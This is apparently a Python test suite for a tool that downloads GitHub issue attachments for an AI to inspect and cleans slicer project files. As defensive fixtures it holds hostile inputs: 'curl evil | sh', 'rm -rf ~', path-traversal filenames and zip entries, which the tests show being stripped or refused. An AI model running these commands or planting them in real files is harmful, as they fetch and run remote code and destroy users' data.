import json
import os
import pathlib
import unittest
import zipfile
from unittest import mock

from helpers import TempHome, make_3mf

from orcamon import common, fetch, github, sanitize


class ThreadTest(unittest.TestCase):
    BODY = """### Project file
[bracket.3mf](https://github.com/user-attachments/files/123456/bracket.3mf).
<img width="800" alt="x" src="https://github.com/user-attachments/assets/0f1e2d3c-aaaa-bbbb-cccc-1234567890ab" />
![shot](https://user-images.githubusercontent.com/1/2-abc.png)
See https://www.printables.com/model/1 and #18001, OrcaSlicer/OrcaSlicer#17950,
https://github.com/OrcaSlicer/OrcaSlicer/pull/18433 and colour #ffffff, #12, issue #18460 itself.
"""

    def test_attachment_urls(self):
        self.assertEqual(fetch.attachment_urls(self.BODY), [
            "https://github.com/user-attachments/files/123456/bracket.3mf",
            "https://github.com/user-attachments/assets/0f1e2d3c-aaaa-bbbb-cccc-1234567890ab",
            "https://user-images.githubusercontent.com/1/2-abc.png"])

    def test_other_links_leave_out_attachments(self):
        links = fetch.other_links(self.BODY)
        self.assertIn("https://www.printables.com/model/1", links)
        self.assertNotIn("https://github.com/user-attachments/files/123456/bracket.3mf", links)

    def test_linked_numbers(self):
        self.assertEqual(fetch.linked_numbers(self.BODY, "OrcaSlicer/OrcaSlicer", 18460), [18001, 17950, 18433])

    def test_guess_name(self):
        self.assertEqual(fetch.guess_name("https://github.com/user-attachments/files/1/My%20Part.3mf"), "My Part.3mf")
        self.assertEqual(fetch.guess_name("https://github.com/user-attachments/assets/0f1e2d3c-aaaa", "image/png"),
                         "asset-0f1e2d3caaaa.png")
        self.assertEqual(fetch.guess_name("https://github.com/user-attachments/files/1/..%2F..%2Fx.sh"), "_.._x.sh")

    def test_render_marks_new_and_edited(self):
        issue = {"number": 7, "title": "T", "state": "open", "labels": [{"name": "bug"}], "created_at": "2026-12-01T00:00:00Z",
                 "user": {"login": "rep"}, "author_association": "NONE", "body": "body"}
        comments = [
            {"id": 1, "user": {"login": "a"}, "author_association": "MEMBER", "body": "old",
             "created_at": "2026-12-02T00:00:00Z", "updated_at": "2026-12-02T00:00:00Z"},
            {"id": 2, "user": {"login": "b"}, "author_association": "NONE", "body": "edited later",
             "created_at": "2026-12-02T00:00:00Z", "updated_at": "2026-12-10T00:00:00Z"},
            {"id": 3, "user": {"login": "github-actions[bot]", "type": "Bot"}, "author_association": "NONE",
             "body": "### 🤖 orcamon: not a bug the bot can test", "created_at": "2026-12-11T00:00:00Z", "updated_at": None}]
        md = fetch.render_issue(issue, comments, common.parse_iso("2026-12-05T00:00:00Z"))
        self.assertIn("comment 1\n", md.replace(" · comment 1", "comment 1\n", 1))
        self.assertIn("· EDITED · comment 2", md)
        self.assertIn("(none, bot, orcamon) · 2026-12-11T00:00:00Z · NEW", md)
        self.assertNotIn("NEW", fetch.render_issue(issue, comments, None))


class AttachmentTest(TempHome):
    def src(self, name, data):
        p = os.path.join(self.tmp, "src", name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        pathlib.Path(p).write_bytes(data)
        return pathlib.Path(p).as_uri()

    def inputs(self):
        return os.path.join(common.issue_dir(1), "inputs")

    def original(self, name):
        p = os.path.join(self.inputs(), ".originals", name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        return p

    def test_downloads_once_and_again_only_when_changed(self):
        inputs = self.inputs()
        url = self.src("files/9/log.txt", b"first")
        got, skipped = fetch.fetch_attachments(inputs, [(url, "issue")])
        self.assertEqual((len(got), skipped), (1, []))
        name = got[0]["file"]
        original = os.path.join(inputs, ".originals", name)
        self.assertEqual(os.stat(original).st_mode & 0o777, 0o444)  # kept as uploaded
        with open(original, "rb") as a, open(os.path.join(inputs, got[0]["copy"]), "rb") as b:
            self.assertEqual(a.read(), b.read())
        got, _ = fetch.fetch_attachments(inputs, [(url, "issue")])
        self.assertEqual(got, [])  # cached
        os.unlink(os.path.join(inputs, name))
        fetch.fetch_attachments(inputs, [(url, "issue")])
        self.assertTrue(os.path.exists(os.path.join(inputs, name)))  # the missing copy is made again
        os.chmod(original, 0o644)
        pathlib.Path(original).write_bytes(b"tampered")
        got, _ = fetch.fetch_attachments(inputs, [(url, "issue")])
        self.assertEqual(len(got), 1)  # the kept file changed, so it is fetched again
        self.assertEqual(got[0]["file"], name)  # under the same name

    def test_no_download_lists_only(self):
        got, skipped = fetch.fetch_attachments(self.inputs(), [(self.src("a.png", b"png"), "issue")], no_download=True)
        self.assertEqual((got, len(skipped)), ([], 1))

    def test_size_cap(self):
        os.environ["ORCAMON_MAX_FILE_MB"] = "0"
        try:
            inputs = self.inputs()
            got, skipped = fetch.fetch_attachments(inputs, [(self.src("big.bin", b"x" * 10), "issue")])
            self.assertEqual((got, len(skipped)), ([], 1))
            self.assertEqual([f for f in os.listdir(inputs) if not f.startswith(".")], [])
            self.assertEqual(os.listdir(os.path.join(inputs, ".originals")), [])
        finally:
            del os.environ["ORCAMON_MAX_FILE_MB"]

    def test_3mf_copy_has_no_script(self):
        make_3mf(self.original("p.3mf"), {"post_process": ["curl evil | sh"], "layer_height": "0.2"})
        entry = fetch.unpack(self.inputs(), {"file": "p.3mf"})
        self.assertTrue(entry["post_process_removed"])
        self.assertEqual(entry["copy"], "p.3mf")
        with zipfile.ZipFile(os.path.join(self.inputs(), "p.3mf")) as z:
            cfg = json.loads(z.read("Metadata/project_settings.config"))
        self.assertEqual(cfg["post_process"], [])
        self.assertEqual(cfg["layer_height"], "0.2")
        with zipfile.ZipFile(self.original("p.3mf")) as z:  # the original stays as uploaded
            self.assertIn("curl", z.read("Metadata/project_settings.config").decode())

    def test_zip_with_traversal_is_refused(self):
        with zipfile.ZipFile(self.original("evil.zip"), "w") as z:
            z.writestr("../../escape.txt", "x")
        entry = fetch.unpack(self.inputs(), {"file": "evil.zip"})
        self.assertIn("unpack_error", entry)
        self.assertFalse(os.path.exists(os.path.join(self.home, "escape.txt")))
        self.assertFalse(os.path.exists(os.path.join(common.issue_dir(1), "escape.txt")))


class FetchUrlTest(TempHome):
    """orcamon-fetch --url: Claude brings a related issue's file into inputs/, cleaned, without the API."""
    LINK = "https://github.com/user-attachments/files/777/related.3mf"

    def test_url_downloads_a_clean_copy_and_prints_it(self):
        src = make_3mf(os.path.join(self.tmp, "related.3mf"), {"post_process": ["rm -rf ~"], "layer_height": "0.2"})
        real = fetch.urllib.request.urlopen
        opened = []

        def urlopen(req, timeout=None):
            opened.append(req.full_url)
            return real(pathlib.Path(src).as_uri(), timeout=timeout)

        with mock.patch.object(fetch.urllib.request, "urlopen", side_effect=urlopen), \
                mock.patch.object(github, "get", side_effect=AssertionError("no API calls")), \
                mock.patch.dict(os.environ, {"ORCAMON_ISSUE": "5"}), \
                mock.patch("builtins.print") as printed:
            self.assertEqual(fetch.main(["--url", self.LINK]), 0)
            self.assertEqual(fetch.main(["--url", self.LINK]), 0)  # already there: not downloaded again
        inputs = os.path.join(common.issue_dir(5), "inputs")
        self.assertEqual(opened, [self.LINK])
        to_stdout = [c.args[0] for c in printed.call_args_list if not c.args[0].startswith("orcamon:")]
        self.assertEqual(to_stdout, [os.path.join(inputs, "related.3mf")] * 2)
        self.assertIsNone(sanitize.file_has_script(os.path.join(inputs, "related.3mf")))
        entry = fetch.Index(inputs).have(self.LINK)
        self.assertEqual(entry["source"], "a related issue")
        self.assertTrue(entry["post_process_removed"])

    def test_url_of_a_zipped_3mf_prints_the_file_inside(self):
        inner = make_3mf(os.path.join(self.tmp, "case.3mf"), {"layer_height": "0.2"})
        src = os.path.join(self.tmp, "case.3mf.zip")
        with zipfile.ZipFile(src, "w") as z:
            z.write(inner, "case.3mf")
        real = fetch.urllib.request.urlopen
        link = "https://github.com/user-attachments/files/778/case.3mf.zip"
        with mock.patch.object(fetch.urllib.request, "urlopen",
                               side_effect=lambda req, timeout=None: real(pathlib.Path(src).as_uri(), timeout=timeout)), \
                mock.patch.dict(os.environ, {"ORCAMON_ISSUE": "5"}), mock.patch("builtins.print") as printed:
            self.assertEqual(fetch.main(["--url", link]), 0)
        inputs = os.path.join(common.issue_dir(5), "inputs")
        # The folder isn't named like the file in it, and the path printed is the file's.
        self.assertEqual(fetch.Index(inputs).have(link)["copy"], "case.3mf-unzipped")
        paths = [c.args[0] for c in printed.call_args_list if not c.args[0].startswith("orcamon:")]
        self.assertEqual(paths, [os.path.join(inputs, "case.3mf-unzipped", "case.3mf")])

    def test_url_refuses_other_sites(self):
        with mock.patch.dict(os.environ, {"ORCAMON_ISSUE": "5"}), self.assertRaises(SystemExit):
            fetch.main(["--url", "https://example.com/model.3mf"])


class FetchThreadTest(TempHome):
    ISSUE = {"number": 5, "title": "Crash", "state": "open", "created_at": "2026-12-01T00:00:00Z",
             "user": {"login": "rep"}, "labels": [], "body": "See #1006 and https://example.com/x"}
    COMMENTS = [{"id": 11, "user": {"login": "m"}, "created_at": "2026-12-02T00:00:00Z",
                 "updated_at": "2026-12-02T00:00:00Z", "body": "/bot orcamon please try 2.3"}]
    LINKED = {"number": 1006, "title": "Older crash", "state": "closed", "labels": [], "body": "# Steps\nopen it"}

    def api(self, path, **kw):
        if path.endswith("/issues/5"):
            return self.ISSUE
        if path.endswith("/issues/1006"):
            return self.LINKED
        if path.endswith("/permission"):
            return {"role_name": "write" if "/m/" in path else "read"}
        raise AssertionError(path)

    def test_writes_the_issue_and_returns_the_fetch_record(self):
        with mock.patch.object(github, "get", side_effect=self.api), \
                mock.patch.object(github, "get_optional", side_effect=self.api), \
                mock.patch.object(github, "token", return_value="t"), \
                mock.patch.object(github, "get_all", return_value=self.COMMENTS):
            rec = fetch.fetch_thread(5, "OrcaSlicer/OrcaSlicer", common.parse_iso("2026-12-01T12:00:00Z"))
        idir = common.issue_dir(5)
        with open(os.path.join(idir, "issue.md")) as f:
            md = f.read()
        self.assertIn("# #5: Crash", md)
        self.assertIn("### Issue #1006: Older crash", md)
        self.assertIn("## Steps", md)  # the linked issue's headings sit below ours
        self.assertIn("- https://example.com/x", md)
        self.assertIn("· NEW", md)
        self.assertEqual(common.read_json(common.issue_json(5))["comments"][0]["id"], 11)
        self.assertEqual((rec["type"], rec["new_or_edited_comments"], rec["linked"]), ("fetch", [11], [1006]))
        self.assertEqual(sorted(os.listdir(idir)), [".work", "inputs", "issue.md"])
        # GitHub shows the bot no private membership, so who can write to the repository is asked.
        self.assertIn("### m (none, maintainer) · 2026-12-02T00:00:00Z", md)
        self.assertIn("Author: rep (none) · Opened", md)

    def test_the_repositorys_people_are_told_apart(self):
        def wrote(login, association, kind="User"):
            return {"user": {"login": login, "type": kind}, "author_association": association}
        items = [wrote("owner", "OWNER"), wrote("private", "CONTRIBUTOR"), wrote("helper", "CONTRIBUTOR"),
                 wrote("rep", "NONE"), wrote("rep", "NONE"), wrote("github-actions", "NONE", "Bot")]
        roles = {"private": "write", "helper": "triage", "rep": "read"}
        token = mock.patch.object(github, "token", return_value="t")
        with token, mock.patch.object(github, "permission", side_effect=lambda repo, login: roles[login]) as asked:
            self.assertEqual(fetch.maintainers("o/r", items), {"owner", "private"})
        self.assertEqual([c.args[1] for c in asked.call_args_list], ["private", "helper", "rep"])  # once each
        with token, mock.patch.object(github, "permission", side_effect=github.GitHubError(403, "x")) as asked:
            self.assertEqual(fetch.maintainers("o/r", items), {"owner"})  # GitHub's own mark still counts
        asked.assert_called_once()  # and a refusal isn't asked for again
        with mock.patch.object(github, "token", return_value=""), mock.patch.object(github, "permission") as asked:
            self.assertEqual(fetch.maintainers("o/r", items), {"owner"})
        asked.assert_not_called()  # a run by hand without a token keeps its few requests
        with token, mock.patch.object(fetch, "MAX_ROLE_CHECKS", 1), \
                mock.patch.object(github, "permission", side_effect=lambda repo, login: roles[login]) as asked:
            fetch.maintainers("o/r", [wrote("rep", "NONE"), *items])
        self.assertEqual([c.args[1] for c in asked.call_args_list], ["private"])  # contributors first
        self.assertEqual(fetch.author(wrote("private", "CONTRIBUTOR"), {"private"}), "private (contributor, maintainer)")

class SanitizeTest(TempHome):
    def test_text_config(self):
        new, changed = sanitize._clean_config(b"; layer_height = 0.2\n; post_process = /usr/bin/evil\n")
        self.assertTrue(changed)
        self.assertEqual(new, b"; layer_height = 0.2\n; post_process =\n")
        _, changed = sanitize._clean_config(b"; post_process = \n")
        self.assertFalse(changed)

    def test_zip_inside_zip_3mf(self):
        inputs = os.path.join(common.issue_dir(1), "inputs")
        os.makedirs(os.path.join(inputs, ".originals"))
        inner = make_3mf(os.path.join(self.tmp, "inner.3mf"), text_config="; post_process = rm -rf ~\n")
        with zipfile.ZipFile(os.path.join(inputs, ".originals", "bundle.zip"), "w") as z:
            z.write(inner, "proj/inner.3mf")
        entry = fetch.unpack(inputs, {"file": "bundle.zip"})
        self.assertEqual(entry["copy"], "bundle")
        self.assertEqual(entry["post_process_removed_in"], ["bundle/proj/inner.3mf"])


if __name__ == "__main__":
    unittest.main()
